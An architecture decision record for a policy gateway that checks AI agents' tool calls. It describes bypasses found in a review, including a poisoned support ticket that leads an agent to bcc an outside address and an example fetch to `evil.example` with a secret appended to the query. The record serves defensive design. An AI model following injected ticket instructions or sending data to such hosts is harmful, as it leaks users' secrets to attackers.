# ADR 0029: Every recipient, content-based coverage, credentials, and policy state in the ledger

Status: accepted (0.9.1)

## Context

An external review of 0.9.0 (December 2026) broke the protection several ways with a real MCP server and client:

1. An email sink checked only `/to`, so `to: <internal>, bcc: <address from the ticket>` was allowed; a list in `to` failed closed.
2. The `support-agent` and `money-moving` packs relied on tool names, so `gmail_send_message`, `create_draft`, Slack `send_message` and `http_post` were allowed to send to an address from a poisoned ticket.
3. The `everyday` catch-all excluded read-named tools, so `fetch https://evil.example/?k=<secret>` (a planted host with data appended) was allowed.
4. Credentials in outbound arguments (`DB_PASSWORD=...` in an issue comment) were not checked by any template, and the ledger stored an AWS secret key and `password: hunter2` in plaintext.
5. Budget and first-seen tables sat outside the hash chain: changing them reset a daily budget and `ledger verify` still said OK.

## Decision

- **Recipients.** A sink argument may name more places (`also: [/cc, /bcc, ...]`); each place may hold a value, an array, a recipient string (`A <a@x>, b@y`) or `{ name, email }` objects. The rules run once per value, and the call gets the most restrictive verdict any one value gets alone. Rejected: "any value matches" semantics, which lets an internal recipient's `allow` carry an outside one through. A comma-separated string shares one provenance path, so all its values see each other's provenance hits: stricter, never looser. More than 512 combinations fail closed.
- **Sink tools** may be a list of globs (`['*send*mail*', '*mail*send*']`).
- **Content, not names.** Conditions gain `kinds` (on `provenance`) and `label` (on `near`). Every template gains `ask-changed-untrusted-url` (any tool, reads included: a URL on a host named by untrusted content with a changed path or query) and `ask-secret-in-arguments`; `support-agent` and `money-moving` gain `ask-untrusted-destination-in-any-tool`. Following an untrusted link exactly as written stays allowed: it sends nothing the author did not already have. The packs leave their own sink tools to their sink rules, which check every recipient against the allowlist.
- **Credentials.** One detector, `findSecrets` in `@sudowall/core`, at two levels: `strict` for policy decisions (shaped provider keys, PEM blocks, JWT, bearer, 40-character AWS secrets with mixed case and digits, UPPER_CASE `..._PASSWORD=` assignments, placeholders excluded) and `aggressive` for redaction (adds `password: x` in any case). Built-in redaction becomes version 2.
- **State in the ledger.** `first_seen` and `total_gt` state are `policy.state` events (event schema 3), appended in the same SQLite transaction discipline as every other entry and read through partial expression indexes on `ledger_entries`. Changing state now means changing signed entries: the triggers refuse it, and `ledger verify` fails if it is forced. Rows from the 0.9.0 tables are imported once, followed by an `import-done` marker; rows written to those tables afterwards are ignored and reported by `ledger verify`. Rejected: keeping the tables as a cache cross-checked by verify, which leaves a running gateway deciding on unverified rows.

## Consequences

- A ledger written by 0.9.1 holds schema 3 events; 0.9.0 reports `NEWER_VERSION` for it instead of misreading it (ADR 0024).
- `policy.state` events go straight to the ledger, not through the session's event sinks, so a Cribl export does not carry them (they hold only keyed hashes and amounts).
- Spend events are never pruned (append-only); lookups stay indexed (backlog).
- Values the model rewrites (`a (at) b (dot) example`, base64) are still not traced: matching works on copied values. This stays an honest limit, now in the README.
